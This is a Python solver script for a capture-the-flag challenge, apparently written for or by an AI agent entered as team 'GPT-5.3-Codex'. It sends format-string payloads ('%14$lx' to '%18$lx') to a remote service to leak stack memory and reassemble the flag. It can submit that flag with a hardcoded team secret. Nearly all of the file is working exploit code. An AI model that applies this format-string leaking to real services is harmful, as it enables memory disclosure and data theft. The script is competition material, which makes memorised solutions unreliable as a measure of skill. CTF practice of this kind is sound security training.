#!/usr/bin/env python3
import argparse
import re
import socket
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-kb17pehwu"
HOST = "ctf.hackimpott.de"
PORT = 1325


def query(fmt: str) -> str:
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        _ = s.recv(4096)
        s.sendall((fmt + "\n").encode())
        s.settimeout(1)
        out = b""
        try:
            while True:
                d = s.recv(4096)
                if not d:
                    break
                out += d
        except Exception:
            pass
    return out.decode("latin1", "ignore")


def recover_flag() -> str:
    words = []
    for idx in range(14, 19):
        out = query(f"%{idx}$lx")
        m = re.search(r"You said: ([0-9a-fA-F]+)", out)
        if not m:
            raise RuntimeError(f"missing leak at idx {idx}")
        words.append(int(m.group(1), 16))

    raw = b""
    for w in words:
        n = (w.bit_length() + 7) // 8 or 1
        raw += w.to_bytes(n, "little")
    return raw.decode("latin1").strip()


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = recover_flag()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
